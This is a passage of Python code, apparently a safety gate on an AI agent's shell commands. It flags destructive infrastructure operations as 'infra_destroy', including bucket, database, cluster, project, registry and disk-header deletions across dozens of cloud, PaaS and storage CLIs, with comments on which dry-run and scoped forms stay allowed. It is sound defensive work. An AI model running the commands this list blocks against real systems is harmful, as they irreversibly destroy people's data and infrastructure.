        hits.append("infra_destroy")
    if cmd == "mc" and not dry_run and (
            (sub[:1] == ["rm"]
             and ("--recursive" in sub or "r" in short))
            or (sub[:1] == ["rb"]
                and ("--force" in sub or "f" in short))):
        hits.append("infra_destroy")
    if cmd == "b2" and not dry_run and (
            sub[:1] == ["delete-bucket"]
            or (sub[:1] == ["rm"]
                and ("--recursive" in sub or "r" in short))):
        hits.append("infra_destroy")
    if cmd == "s3cmd" and not dry_run and sub[:1] in (
            ["rb"], ["del"], ["rm"]) and (
            "--recursive" in sub or "r" in short):
        hits.append("infra_destroy")
    if cmd == "az" and not dry_run and sub[:3] == [
            "storage", "blob", "delete-batch"]:
        hits.append("infra_destroy")
    if cmd == "firebase" and sub[:1] == ["firestore:delete"] \
            and "--all-collections" in sub:
        hits.append("infra_destroy")
    if cmd == "vercel" and sub[:2] in (
            ["project", "rm"], ["project", "remove"],
            ["projects", "rm"], ["projects", "remove"]):
        hits.append("infra_destroy")
    if cmd == "railway" and (
            sub[:1] == ["delete"]
            or sub[:2] in (["project", "delete"],
                           ["project", "rm"],
                           ["project", "remove"],
                           ["volume", "delete"],
                           ["bucket", "delete"],
                           ["environment", "delete"])):
        hits.append("infra_destroy")
    if cmd == "render" and sub[:2] in (
            ["services", "delete"], ["service", "delete"]):
        hits.append("infra_destroy")
    # PaaS data-service teardown the tables missed: a Railway
    # service delete (remove/rm aliases) takes the service and
    # its attached data, Heroku addons:destroy permanently
    # deletes the add-on resource itself (a database or cache,
    # unlike addons:detach, which only unlinks it) and
    # redis:flushall empties the key-value store like FLUSHALL,
    # a Turso group destroy deletes every database in the group
    # (db destroy was already gated), and a recursive Supabase
    # storage rm empties a bucket prefix like gsutil rm -r.
    # Reads, detach, one storage object, and one Railway
    # variable delete stay allowed.
    if cmd == "railway" and sub[:2] in (
            ["service", "delete"], ["service", "remove"],
            ["service", "rm"]):
        hits.append("infra_destroy")
    if cmd == "heroku" and sub[:1] in (
            ["addons:destroy"], ["redis:flushall"]):
        hits.append("infra_destroy")
    if cmd == "turso" and sub[:2] == ["group", "destroy"]:
        hits.append("infra_destroy")
    if cmd == "supabase" and sub[:2] == ["storage", "rm"] and (
            "-r" in sub or "--recursive" in sub):
        hits.append("infra_destroy")
    # Managed-datastore deletion through the alternate clients
    # an agent reaches for after the provider CLI: the Firestore
    # database, Hosting site, whole Realtime Database (root
    # path only), Upstash Redis/vector/search index, team, or
    # blob bucket (delete takes empty buckets, rb --force
    # empties then removes),
    # Aiven service, Render Postgres/Key Value instance, and
    # Neon database itself. Preview forms stay allowed: Render
    # pg/kv delete only previews without --confirm, Upstash
    # delete takes --dry-run, and avn power-off keeps the data.
    # Scoped forms stay allowed too: one Realtime Database path,
    # one Upstash backup, and preview-branch cleanup on Neon
    # and PlanetScale (the database delete is already gated).
    if cmd == "firebase" and sub[:1] in (
            ["firestore:databases:delete"],
            ["hosting:sites:delete"],
            ["projects:delete"]):
        hits.append("infra_destroy")
    if cmd == "firebase" and sub[:2] == ["database:remove", "/"]:
        hits.append("infra_destroy")
    if cmd == "upstash" and not dry_run and sub[:2] in (
            ["redis", "delete"], ["vector", "delete"],
            ["search", "delete"], ["team", "delete"],
            ["blob", "delete"], ["blob", "rb"]):
        hits.append("infra_destroy")
    if cmd == "avn" and sub[:2] == ["service", "terminate"]:
        hits.append("infra_destroy")
    if cmd == "render" and sub[:2] in (
            ["pg", "delete"], ["kv", "delete"]) \
            and "--confirm" in sub:
        hits.append("infra_destroy")
    if cmd == "neonctl" and sub[:2] == ["databases", "delete"]:
        hits.append("infra_destroy")
    # Zone and org teardowns through the two cf clients and
    # flarectl: flarectl zone delete (z alias) removes the
    # whole Cloudflare zone, the generated Cloudflare cf
    # zones/accounts delete removes the zone or the account
    # with everything under it, and Cloud Foundry cf
    # delete-org/delete-space takes every app and service
    # inside, delete-service the service instance itself
    # (often the database), and delete the app. Scoped
    # forms stay allowed: one DNS record delete, a cache
    # purge, one route delete, stop, and list/info reads.
    # The Cloudflare cf --dry-run preview stays allowed.
    if cmd == "flarectl" and sub[:2] in (
            ["zone", "delete"], ["z", "delete"]):
        hits.append("infra_destroy")
    if cmd == "cf" and not dry_run and (
            sub[:1] in (["delete-org"], ["delete-space"],
                        ["delete-service"], ["delete"])
            or sub[:2] in (["zones", "delete"],
                           ["accounts", "delete"])):
        hits.append("infra_destroy")
    # Whole-resource deletion through the PaaS and data-plane
    # clients the provider-CLI table does not name: the project,
    # volume, database, bucket, namespace, queue, app, or secret
    # itself. Read forms and scoped single-key deletes stay
    # allowed; a plain nomad job stop (no -purge) stays allowed.
    if cmd == "supabase" and sub[:2] == ["projects", "delete"]:
        hits.append("infra_destroy")
    if cmd == "hb" and sub[:2] == ["projects", "delete"]:
        hits.append("infra_destroy")
    # Knock CLI: knock mapi takes a path
    # relative to /v1, so mapi
    # /environments/<slug> with a DELETE
    # method is the environment teardown
    # above (verified in the official CLI
    # docs; --force skips its confirmation
    # prompt). A dry run only prints the
    # request, and scoped mapi deletes such
    # as one webhook stay allowed.
    if cmd == "knock" and not dry_run \
            and sub[:1] == ["mapi"] \
            and any(re.fullmatch(
                    r"/environments/[^/?#]+",
                    a.split("?")[0])
                    for a in sub[1:]) \
            and any(
                (a in ("-X", "--method")
                 and i + 1 < len(sub)
                 and sub[i + 1].upper() == "DELETE")
                or a.upper() in (
                    "--METHOD=DELETE", "-XDELETE")
                for i, a in enumerate(sub)):
        hits.append("infra_destroy")
    if cmd in ("fly", "flyctl") and sub[:2] == [
            "volumes", "destroy"]:
        hits.append("infra_destroy")
    if cmd == "doctl" and sub[:2] == ["databases", "delete"]:
        hits.append("infra_destroy")
    if cmd == "wrangler" and sub[:3] in (
            ["r2", "bucket", "delete"],
            ["kv", "namespace", "delete"]) or (
            cmd == "wrangler" and sub[:2] in (
                ["d1", "delete"], ["queues", "delete"])):
        hits.append("infra_destroy")
    if cmd == "dokku" and sub[:1] == ["apps:destroy"]:
        hits.append("infra_destroy")
    if cmd == "koyeb" and sub[:2] in (
            ["apps", "delete"], ["services", "delete"]):
        hits.append("infra_destroy")
    # Coolify whole-resource deletes: the app, database
    # (configurations, volumes, and networks go by
    # default), or service itself. Scoped forms stay
    # allowed: one preview, env var, storage, or backup
    # delete, context and config-link deletes, and reads.
    if cmd == "coolify" and sub[:2] in (
            ["app", "delete"], ["database", "delete"],
            ["service", "delete"]):
        hits.append("infra_destroy")
    # Dokploy whole-resource teardowns (generated CLI,
    # dokploy <group> <action> --<group>Id): the
    # application, compose stack, project, environment,
    # or database service itself. Scoped forms stay
    # allowed: project all/one reads, deploy/stop/start,
    # and domain, port, or redirect deletes.
    if cmd == "dokploy" and sub[:2] in (
            ["application", "delete"],
            ["compose", "delete"],
            ["project", "remove"],
            ["environment", "remove"],
            ["postgres", "remove"], ["redis", "remove"],
            ["mysql", "remove"], ["mariadb", "remove"],
            ["mongo", "remove"], ["libsql", "remove"]):
        hits.append("infra_destroy")
    # Appwrite zero delete removes the linked Zero
    # project irreversibly, bare or through the
    # appwrite-cli package runner. Zero status, list,
    # and console reads stay allowed.
    if db_cmd in ("appwrite", "appwrite-cli") and \
            db_sub[:2] == ["zero", "delete"]:
        hits.append("infra_destroy")
    # Rancher CLI teardowns. Mutating commands are
    # dry-run/apply: the bare form is refused and
    # --dry-run only previews, so only the --apply form
    # gates. Scoped deletes (token, cloud-credential,
    # user) and reads stay allowed.
    if cmd == "rancher" and not dry_run and "--apply" in sub \
            and sub[:2] in (
                ["delete", "provisioning-cluster"],
                ["delete", "project"],
                ["delete", "namespace"],
                ["delete", "virtual-cluster"],
                ["app", "uninstall"],
                ["cluster", "restore-etcd-snapshot"]):
        hits.append("infra_destroy")
    # Northflank (nf) and Qovery whole-resource
    # teardowns: the project, service, addon, or volume
    # itself, and the Qovery environment or service
    # itself. Scoped forms stay allowed: one Northflank
    # secret/context delete, Qovery env var, domain, or
    # external-secret delete, stop/list reads, and a
    # plain qovery demo destroy (local k3d only; the
    # --delete-qovery-config form removes the cloud
    # config too and gates).
    if cmd in ("northflank", "nf") and sub[:2] in (
            ["delete", "project"], ["delete", "service"],
            ["delete", "addon"],
            ["delete", "external-addon"],
            ["delete", "volume"]):
        hits.append("infra_destroy")
    if cmd == "qovery" and (
            sub[:2] in (["environment", "delete"],
                        ["application", "delete"],
                        ["container", "delete"],
                        ["database", "delete"],
                        ["cronjob", "delete"],
                        ["lifecycle", "delete"])
            or (sub[:2] == ["demo", "destroy"] and any(
                a == "--delete-qovery-config" or
                a.startswith("--delete-qovery-config=")
                for a in sub))):
        hits.append("infra_destroy")
    # Werf teardowns: dismiss purges the Helm release
    # (and optionally the namespace), purge deletes all
    # project images in the registry including in-use
    # ones. Cleanup (unused images only), converge/build,
    # managed-images add, and meta-repo detach/migrate
    # stay allowed.
    if cmd == "werf" and sub[:1] in (["dismiss"], ["purge"]):
        hits.append("infra_destroy")
    # HCP Waypoint, legacy Waypoint, and Porter
    # teardowns: destroying the application/add-on and
    # its infrastructure, every resource created for an
    # app or project, uninstalling the Waypoint server,
    # and running a Porter bundle uninstall action
    # against real infrastructure. Scoped forms stay
    # allowed: one HCP action delete, a Porter
    # credential/parameter set or installation record
    # delete, and list/up/deploy/logs reads.
    if cmd == "hcp" and sub[:3] in (
            ["waypoint", "applications", "destroy"],
            ["waypoint", "add-ons", "destroy"]):
        hits.append("infra_destroy")
    if cmd == "waypoint" and (
            sub[:1] == ["destroy"]
            or sub[:2] in (["project", "destroy"],
                           ["server", "uninstall"])):
        hits.append("infra_destroy")
    if cmd == "porter" and (
            sub[:1] == ["uninstall"]
            or sub[:2] == ["installations", "uninstall"]):
        hits.append("infra_destroy")
    # Sevalla and Zeabur whole-resource teardowns: the
    # app, database (data and snapshot backups),
    # static site, load balancer, object-storage
    # bucket, or pipeline (with its preview apps)
    # itself, and the Zeabur project or service
    # itself, bare or through the npx zeabur@latest
    # runner. Scoped forms stay allowed: Sevalla
    # project grouping, webhook, api-key, registry,
    # global-env-var, and usage-alert deletes, app
    # suspend, --dry-run forms, and list reads.
    if cmd == "sevalla" and not dry_run and sub[:2] in (
            ["apps", "delete"], ["databases", "delete"],
            ["static-sites", "delete"],
            ["load-balancers", "delete"],
            ["object-storage", "delete"],
            ["pipelines", "delete"]):
        hits.append("infra_destroy")
    if db_cmd == "zeabur" and db_sub[:2] in (
            ["project", "delete"], ["service", "delete"]):
        hits.append("infra_destroy")
    if cmd == "surge" and sub[:1] == ["teardown"]:
        hits.append("infra_destroy")
    if cmd == "modal" and sub[:2] in (
            ["volume", "delete"], ["secret", "delete"]):
        hits.append("infra_destroy")
    if cmd == "influx" and sub[:2] == ["bucket", "delete"]:
        hits.append("infra_destroy")
    # Registry-side image deletion through the daemonless OCI
    # clients: the published image itself, not a local copy.
    # List/inspect/tag/fetch reads stay allowed.
    if cmd in ("crane", "skopeo") and sub[:1] == ["delete"]:
        hits.append("infra_destroy")
    if cmd == "oras" and sub[:2] in (
            ["manifest", "delete"], ["blob", "delete"]):
        hits.append("infra_destroy")
    if cmd == "regctl" and sub[:2] in (
            ["tag", "rm"], ["tag", "delete"],
            ["manifest", "delete"], ["blob", "delete"]):
        hits.append("infra_destroy")
    if cmd == "apptainer" and sub[:1] == ["delete"]:
        hits.append("infra_destroy")
    # Whole-bucket time-series wipe: influx delete with no
    # predicate removes every series in the range; a
    # predicate-scoped delete stays allowed. Deleting the
    # org removes the tenant and everything in it.
    if cmd == "influx" and sub[:1] == ["delete"] and not any(
            a == "--predicate" or a.startswith("--predicate=")
            for a in sub):
        hits.append("infra_destroy")
    if cmd == "influx" and sub[:2] == ["org", "delete"]:
        hits.append("infra_destroy")
    # promtool tsdb delete removes series from the local
    # TSDB; analyze/check reads stay allowed.
    if cmd == "promtool" and sub[:2] == ["tsdb", "delete"]:
        hits.append("infra_destroy")
    # dropuser next to the dropdb already covered, and
    # whole-database drop through neo4j-admin. Info/dump
    # reads stay allowed.
    if cmd == "dropuser" and _targets(args):
        hits.append("infra_destroy")
    if cmd == "neo4j-admin" and sub[:2] == ["database", "drop"]:
        hits.append("infra_destroy")
    # Boolean-flag spellings of the same range deletes:
    # etcdctl --prefix=true / --from-key=true and consul
    # -recurse=true / --recurse (Go flag parsing accepts
    # both dash forms); an explicit =false stays allowed.
    if cmd == "etcdctl" and sub[:1] == ["del"] and any(
            a in ("--prefix", "--from-key")
            or a.startswith(("--prefix=", "--from-key="))
            and a.rsplit("=", 1)[1].lower()
            not in ("false", "0", "no") for a in sub):
        hits.append("infra_destroy")
    if cmd == "consul" and sub[:2] == ["kv", "delete"] \
            and any(a in ("-recurse", "--recurse")
                    or a.startswith(("-recurse=", "--recurse="))
                    and a.rsplit("=", 1)[1].lower()
                    not in ("false", "0", "no") for a in sub):
        hits.append("infra_destroy")
    if cmd == "nomad" and (
            sub[:2] == ["volume", "delete"]
            or (sub[:2] == ["job", "stop"]
                and "-purge" in sub)):
        hits.append("infra_destroy")
    # Whole-resource deletion through the second-tier cloud
    # provider CLIs the big-three table does not name: Scaleway,
    # Oracle, IBM, and Alibaba, plus the Linode/Vultr managed
    # database spellings. Read forms, a scoped endpoint or
    # service-key delete, and a single OSS object stay allowed;
    # the OSS recursive form is gated like mc rm --recursive.
    if cmd == "scw" and sub[:3] in (
            ["instance", "server", "delete"],
            ["instance", "volume", "delete"],
            ["rdb", "instance", "delete"],
            ["k8s", "cluster", "delete"]):
        hits.append("infra_destroy")
    if cmd == "oci" and (
            sub[:3] in (
                ["compute", "instance", "terminate"],
                ["os", "bucket", "delete"],
                ["db", "autonomous-database", "delete"],
                ["bv", "volume", "delete"])
            or (sub[:3] in (["os", "object", "bulk-delete"],
                            ["os", "object",
                             "bulk-delete-versions"])
                and "--dry-run" not in sub)):
        hits.append("infra_destroy")
    if cmd == "ibmcloud" and (
            sub[:2] in (["is", "instance-delete"],
                        ["cos", "bucket-delete"],
                        ["resource", "service-instance-delete"],
                        ["resource", "reclamation-delete"])
            or sub[:3] in (["ks", "cluster", "rm"],
                           ["oc", "cluster", "rm"],
                           ["ce", "project", "delete"],
                           ["code-engine", "project",
                            "delete"])):
        hits.append("infra_destroy")
    # Whole-cluster and whole-server deletes on the managed
    # clients the tables missed: a CockroachDB Cloud cluster
    # delete takes the cluster and all of its data, and a
    # Vultr bare-metal delete permanently removes the server
    # like the gated instance delete. List/get reads and a
    # service-account delete stay allowed.
    if cmd == "ccloud" and sub[:2] == ["cluster", "delete"]:
        hits.append("infra_destroy")
    # Algolia CLI teardown mirrors the API:
    # `algolia indices delete <name>` drops the index
    # and `algolia indices clear <name>` deletes all
    # its records. Listing and search stay allowed.
    if cmd == "algolia" and sub[:2] in (
            ["indices", "delete"], ["indices", "clear"]):
        hits.append("infra_destroy")
    # Cloudinary CLI teardown mirrors the API:
    # `cld admin delete_resources_by_prefix <prefix>`
    # deletes every asset under the prefix. Deleting
    # named assets and listing stay allowed.
    if cmd == "cld" and sub[:2] == [
            "admin", "delete_resources_by_prefix"]:
        hits.append("infra_destroy")
    # Astronomer CLI teardown mirrors the API:
    # `astro deployment delete <id>` cannot be undone
    # and loses DAGs, task history, and metadata;
    # --hard permanently deletes the database and
    # Kubernetes resources. Token deletes, workspace
    # deletes, and listing stay allowed.
    if cmd == "astro" and sub[:2] == ["deployment", "delete"]:
        hits.append("infra_destroy")
    # DBOS teardown: `dbos-cloud app delete <app>`
    # deletes the hosted application and cannot be
    # undone (--dropdb also drops its isolated
    # database and all application data),
    # `dbos-cloud db destroy <instance>` destroys a
    # provisioned Postgres instance, and local
    # `dbos reset` permanently deletes all workflow
    # and step metadata in the system database.
    # Single-workflow cancel/resume/fork, deploy,
    # migrate, and listing stay allowed.
    if cmd == "dbos-cloud" and sub[:2] in (
            ["app", "delete"], ["db", "destroy"]):
        hits.append("infra_destroy")
    if cmd == "dbos" and sub[:1] == ["reset"]:
        hits.append("infra_destroy")
    if cmd == "vultr-cli" and sub[:2] == ["bare-metal", "delete"]:
        hits.append("infra_destroy")
    if cmd == "aliyun" and len(sub) >= 2 and (
            (sub[0] in ("ecs", "rds")
             and sub[1].lower() in ("deleteinstance",
                                    "deletedbinstance"))
            or (sub[0] in ("oss", "ossutil")
                and (sub[1] == "rb"
                     or (sub[1] == "rm" and any(
                         a in ("-r", "--recursive", "-rf", "-fr")
                         for a in sub[2:]))))):
        hits.append("infra_destroy")
    if cmd == "ossutil" and (
            sub[:1] == ["rb"]
            or (sub[:1] == ["rm"] and any(
                a in ("-r", "--recursive", "-rf", "-fr")
                for a in sub[1:]))):
        hits.append("infra_destroy")
    # Object-storage bulk deletes on the clients the tables
    # missed: Tencent COS and Huawei OBS recursive rm (and the
    # COS bucket rb), Qiniu qshell batchdelete, and the Ceph
    # RGW admin bucket removal plus user/account removal with
    # --purge-data. One named object, a plain user removal,
    # and reads stay allowed.
    if cmd == "coscli" and (
            sub[:1] == ["rb"]
            or (sub[:1] == ["rm"] and any(
                a in ("-r", "--recursive", "-rf", "-fr")
                for a in sub[1:]))):
        hits.append("infra_destroy")
    if cmd == "obsutil" and sub[:1] == ["rm"] and any(
            a in ("-r", "-rf", "-fr") for a in sub[1:]):
        hits.append("infra_destroy")
    if cmd == "qshell" and sub[:1] == ["batchdelete"]:
        hits.append("infra_destroy")
    if cmd == "radosgw-admin" and (
            sub[:2] == ["bucket", "rm"]
            or (sub[:2] in (["user", "rm"], ["account", "rm"])
                and "--purge-data" in sub)):
        hits.append("infra_destroy")
    if cmd == "linode-cli" and sub[:2] in (
            ["databases", "mysql-delete"],
            ["databases", "postgresql-delete"]):
        hits.append("infra_destroy")
    if cmd == "vultr-cli" and sub[:2] == ["database", "delete"]:
        hits.append("infra_destroy")
    # Remaining whole-resource spellings on clients already
    # partly covered: Fly's managed data services and machines,
    # the DigitalOcean Kubernetes cluster, Cloudflare's worker
    # and data products, and JetStream streams/buckets. Scoped
    # forms stay allowed: list reads, one wrangler secret or
    # Pages deployment, one NATS key, object, or consumer.
    if cmd in ("fly", "flyctl") and sub[:2] in (
            ["postgres", "destroy"], ["redis", "destroy"],
            ["mpg", "destroy"], ["storage", "destroy"],
            ["machine", "destroy"], ["machines", "destroy"]):
        hits.append("infra_destroy")
    if cmd == "doctl" and sub[:3] in (
            ["kubernetes", "cluster", "delete"],
            ["k8s", "cluster", "delete"]):
        hits.append("infra_destroy")
    if cmd == "wrangler" and (
            sub[:1] == ["delete"]
            or sub[:3] == ["pages", "project", "delete"]
            or sub[:2] in (["hyperdrive", "delete"],
                           ["vectorize", "delete"],
                           ["workflows", "delete"])):
        hits.append("infra_destroy")
    # NATS JetStream whole-store deletes under their
    # delete/remove/del spellings, next to the rm/purge
    # forms: a stream, KV bucket, or object bucket delete
    # takes every message or object in it. One KV key or
    # object delete
    # (two targets: bucket and name), reads, and listing
    # stay allowed; kv del with only a bucket named is
    # the bucket delete.
    if cmd == "nats" and (
            sub[:2] in (["stream", "rm"], ["stream", "purge"],
                        ["stream", "delete"],
                        ["stream", "remove"], ["kv", "rm"])
            or (sub[:2] in (["object", "rm"], ["obj", "rm"],
                            ["object", "delete"],
                            ["obj", "delete"], ["object", "del"],
                            ["obj", "del"], ["kv", "delete"],
                            ["kv", "del"])
                and len(_targets(sub[2:])) == 1)):
        hits.append("infra_destroy")
    # Local storage teardown below the volume-manager forms
    # already covered: a btrfs subvolume, the physical volume
    # under an LVM stack, the LUKS header (erase or reformat),
    # the RAID superblock, an RBD image or all its snapshots,
    # a Gluster volume, and Ceph pool/filesystem/OSD removal.
    # Reads and one named snapshot stay allowed.
    if cmd == "btrfs" and sub[:2] in (
            ["subvolume", "delete"], ["sub", "delete"],
            ["subvolume", "del"], ["sub", "del"],
            ["device", "remove"], ["device", "delete"]):
        hits.append("infra_destroy")
    if cmd == "pvremove" and _targets(args):
        hits.append("infra_destroy")
    if cmd == "cryptsetup" and sub[:1] in (
            ["luksErase"], ["erase"], ["luksFormat"]):
        hits.append("infra_destroy")
    if cmd == "mdadm" and "--zero-superblock" in args:
        hits.append("infra_destroy")
    if cmd == "rbd" and (
            sub[:1] == ["rm"]
            or sub[:2] == ["snap", "purge"]):
        hits.append("infra_destroy")
    if cmd == "gluster" and sub[:2] == ["volume", "delete"]:
        hits.append("infra_destroy")
    if cmd == "ceph" and (
            sub[:3] == ["osd", "pool", "delete"]
            or sub[:3] in (["fs", "volume", "rm"],
                           ["fs", "subvolume", "rm"])
            or sub[:2] in (["fs", "rm"], ["osd", "purge"],
                           ["osd", "destroy"])):
        hits.append("infra_destroy")
    # The ESXi host-local and Proxmox Backup equivalents:
    # vim-cmd vmsvc/destroy deletes the guest with its files
    # (unregister only drops the inventory entry and power.off
    # is the virsh destroy shape, both allowed), snapshot
    # .removeall takes every snapshot (one named remove is
    # routine), and PBS snapshot forget / prune remove backup
    # history like borg delete/prune. PBS prune --dry-run and
    # listing stay allowed, as does esxcli vm process kill,
    # a hard power-off with no file deletion.
    if cmd == "vim-cmd" and sub[:1] in (
            ["vmsvc/destroy"], ["vmsvc/snapshot.removeall"]):
        hits.append("infra_destroy")
    if cmd == "proxmox-backup-client" and not dry_run and (
            sub[:2] == ["snapshot", "forget"]
            or sub[:1] == ["prune"]):
        hits.append("infra_destroy")
    # OpenStack whole-resource teardown beyond the server,
    # volume, network, and container forms already gated:
    # image, project, stack, database instance, share, and
    # cluster delete each remove the resource itself, like
    # the az image, neonctl project, cloudformation stack,
    # and EKS cluster forms above. Scoped config stays
    # allowed: one user, keypair, flavor, router, subnet,
    # or security group, and list/show reads.
    if cmd == "openstack" and (
            sub[:2] in (["image", "delete"],
                        ["project", "delete"],
                        ["stack", "delete"],
                        ["share", "delete"],
                        ["cluster", "delete"])
            or sub[:3] == ["database", "instance", "delete"]):
        hits.append("infra_destroy")
    # The next tier of provider CLIs names the same teardown
    # differently: Civo removes, Exoscale and UpCloud delete.
    # The instance, volume, cluster, storage, or database
    # itself goes, like the scw and openstack forms above.
    # Robocopy /MIR and /PURGE delete every destination file
    # the source lacks, the rsync --delete shape on Windows;
    # /L only lists. BFG --delete-files/--delete-folders
    # rewrite history to erase the named paths, like
    # git filter-repo. Reads, a scoped firewall remove, a
    # plain robocopy copy, and bfg --version stay allowed.
    if cmd == "civo" and sub[:2] in (
            ["instance", "remove"], ["volume", "remove"],
            ["kubernetes", "remove"],
            # The current Civo CLI spells the same teardowns
            # delete (and rm for instances), with k8s/k3s as
            # cluster aliases; objectstore delete takes the
            # bucket, and domain remove takes the domain with
            # every DNS record. Reads, reboot, config, and a
            # scoped firewall remove stay allowed.
            ["kubernetes", "delete"], ["k8s", "delete"],
            ["k3s", "delete"], ["instance", "delete"],
            ["instance", "rm"], ["objectstore", "delete"],
            ["volume", "delete"], ["domain", "remove"]):
        hits.append("infra_destroy")
    # Whole-account and whole-bucket teardowns on clients
    # already partly covered: Fly orgs delete is not
    # reversible and litefs-cloud clusters destroy takes
    # the cluster; Linode buckets delete and obj rb take
    # the bucket and object-storage cancel ends the
    # service; Scaleway object bucket delete removes the
    # bucket with all its content. One org member, one
    # object, bucket CORS config, and reads stay allowed.
    if cmd in ("fly", "flyctl") and (
            sub[:2] == ["orgs", "delete"]
            or sub[:3] == ["litefs-cloud", "clusters",
                           "destroy"]):
        hits.append("infra_destroy")
    if cmd == "linode-cli" and (
            sub[:3] == ["object-storage", "buckets", "delete"]
            or sub[:2] == ["object-storage", "cancel"]
            or sub[:2] == ["obj", "rb"]):
        hits.append("infra_destroy")
    if cmd == "scw" and sub[:3] == ["object", "bucket",
                                    "delete"]:
        hits.append("infra_destroy")
    # OVHcloud's official CLI names whole-resource teardowns
    # cloud <service> delete: the instance, Kubernetes
    # cluster or node pool, managed database, analytics,
    # registry, or Rancher service, load balancer, network
    # gateway, block volume, file share, object bucket
    # (bulk-delete empties it), or Swift container with all
    # its objects. Reads, reboot, one snapshot, one ssh
    # key, one bucket object, and one database user stay
    # allowed.
    if cmd == "ovhcloud" and (
            sub[:3] in (["cloud", "instance", "delete"],
                        ["cloud", "managed-kubernetes",
                         "delete"],
                        ["cloud", "managed-database",
                         "delete"],
                        ["cloud", "managed-analytics",
                         "delete"],
                        ["cloud", "managed-registry",
                         "delete"],
                        ["cloud", "managed-rancher",
                         "delete"],
                        ["cloud", "loadbalancer", "delete"])
            or sub[:4] in (
                ["cloud", "managed-kubernetes",
                 "nodepool", "delete"],
                ["cloud", "network", "gateway", "delete"])
            or sub[:5] in (
                ["cloud", "storage", "block", "volume",
                 "delete"],
                ["cloud", "storage", "file", "share",
                 "delete"],
                ["cloud", "storage", "swift", "container",
                 "delete"],
                ["cloud", "storage", "object", "bucket",
                 "delete"],
                ["cloud", "storage", "object", "bucket",
                 "bulk-delete"])):
        hits.append("infra_destroy")
    # pvesh is the Proxmox VE API shell: delete on a guest
    # path destroys the VM or container and its disks (the
    # qm/pct destroy shape through the API), and delete on
    # a storage content path destroys the volume. Reads,
    # one user, and one guest snapshot stay allowed.
    if cmd == "pvesh" and sub[:1] == ["delete"] and len(sub) > 1:
        parts = [p for p in sub[1].split("/") if p]
        if (len(parts) == 4 and parts[0] == "nodes"
                and parts[2] in ("qemu", "lxc")) or (
                len(parts) == 6 and parts[0] == "nodes"
                and parts[2] == "storage"
                and parts[4] == "content"):
            hits.append("infra_destroy")
    if cmd == "exo" and sub[:3] == ["compute", "instance",
                                    "delete"]:
        hits.append("infra_destroy")
    if cmd == "upctl" and sub[:2] in (
            ["server", "delete"], ["storage", "delete"],
            ["database", "delete"]):
        hits.append("infra_destroy")
    if cmd == "robocopy" and any(
            a.lower() in ("/mir", "/purge") for a in args) \
            and not any(a.lower() == "/l" for a in args):
        hits.append("infra_destroy")
    if cmd == "bfg" and any(
            a == "--delete-files" or a.startswith("--delete-files=")
            or a == "--delete-folders"
            or a.startswith("--delete-folders=") for a in args):
        hits.append("infra_destroy")
    # PaaS and CMS teardown spellings the tables above miss:
    # a Dokku service plugin destroy takes the datastore
    # itself (apps:destroy was already gated), Kamal remove
    # and its app, accessory, and proxy forms tear the
    # deployment off its servers (global -d/-c flags before
    # the subcommand do not hide it),
    # the grouped b2 bucket delete is delete-bucket under its
    # new name, Amplify delete and env remove and Architect
    # destroy remove the backend resources, and wp db
    # drop/reset, wp site empty, and drush sql drop empty
    # the site database. Reads, unlink, boot, prune, one
    # b2 file or wp post delete, and sql dump stay allowed.
    if cmd == "dokku" and sub[:1] and sub[0].endswith(":destroy"):
        hits.append("infra_destroy")
    # Kamal remove tears the deployment off its servers;
    # mrsk is the pre-rename binary (Traefik, not proxy)
    # with the same remove forms, and accessory
    # remove_service_directory deletes the accessory
    # data directory. Boot, reboot, prune, deploy, and
    # registry logout stay allowed.
    if cmd in ("kamal", "mrsk") and (sub[:1] == ["remove"]
            or sub[:2] in (["app", "remove"],
                           ["accessory", "remove"],
                           ["accessory",
                            "remove_service_directory"],
                           ["proxy", "remove"],
                           ["traefik", "remove"])):
        hits.append("infra_destroy")
    # Self-hosted app-platform and wasm teardown: cloudron
    # uninstall removes the app from its server, dapr
    # uninstall -k removes the control plane from the
    # cluster (--all also deletes its CRDs and resources;
    # bare uninstall is the local runtime and stays
    # allowed), spin cloud/aka app delete is permanent
    # with its default KV store and variables, spin cloud
    # sqlite/kv delete removes the store itself, and wash
    # app delete removes every version (--all-undeployed
    # bulk form included) while undeploy --all takes every
    # app down at once. Single wash undeploy is a
    # redeployable stop and stays allowed, as do oc
    # project context switches and single-pod deletes
    # (oc delete project/namespace already gates above).
    if cmd == "cloudron" and sub[:1] == ["uninstall"]:
        hits.append("infra_destroy")
    if cmd == "dapr" and sub[:1] == ["uninstall"] and (
            "-k" in sub or "--kubernetes" in sub):
        hits.append("infra_destroy")
    if cmd == "spin" and sub[:3] in (
            ["cloud", "apps", "delete"],
            ["aka", "app", "delete"],
            ["cloud", "sqlite", "delete"],
            ["cloud", "kv", "delete"]):
        hits.append("infra_destroy")
    if cmd == "wash" and (
            sub[:2] == ["app", "delete"]
            or (sub[:2] == ["app", "undeploy"]
                and "--all" in sub)):
        hits.append("infra_destroy")
    # Self-hosted home-server teardown: yunohost app
    # remove deletes the app and its data, domain remove
    # also removes apps installed on the domain with their
    # data, and user delete removes the account and
    # mailbox (--purge also the user folder). Umbrel app
    # uninstall permanently deletes all app data and
    # cannot be undone (the ssh wrapper form recurses
    # above). CapRover has no delete verb; app deletion is
    # the generic api call to the appDefinitions/delete
    # path (-t path, -m method in the CLI source).
    # Scoped forms stay allowed: list/info reads, user
    # permission remove, umbreld .query calls and
    # stop/restart/install mutate, caprover api reads and
    # the deleteImages cleanup path.
    if cmd == "yunohost" and sub[:2] in (
            ["app", "remove"], ["domain", "remove"],
            ["user", "delete"]):
        hits.append("infra_destroy")
    if cmd == "umbreld" and sub[:2] == [
            "client", "apps.uninstall.mutate"]:
        hits.append("infra_destroy")
    if cmd == "caprover" and sub[:1] == ["api"] and any(
            "appDefinitions/delete" in a
            and "deleteImages" not in a for a in sub[1:]):
        hits.append("infra_destroy")
    # CasaOS app uninstall (alias down) deletes the app
    # data folder unless -n keeps it, so the -n form stays
    # allowed like other keep-data forms; casaos-uninstall
    # removes the platform itself. List, stop, and start
    # forms stay allowed.
    if cmd == "casaos-cli" and sub[:2] in (
            ["app-management", "uninstall"],
            ["app-management", "down"]) \
            and "-n" not in sub[2:]:
        hits.append("infra_destroy")
    if cmd == "casaos-uninstall":
        hits.append("infra_destroy")
    # Easypanel, Exoframe, and Elestio teardown:
    # easypanel (alias ep) projects destroy permanently
    # deletes the project with its services, files, stack,
    # and network (--yes only skips the prompt); exoframe
    # remove/rm tears down a whole deployment; elestio
    # delete-service deletes the service VM, and projects
    # or clusters delete takes the whole estate, backups
    # included (--force only skips the prompt). Scoped
    # forms stay allowed: easypanel server remove drops a
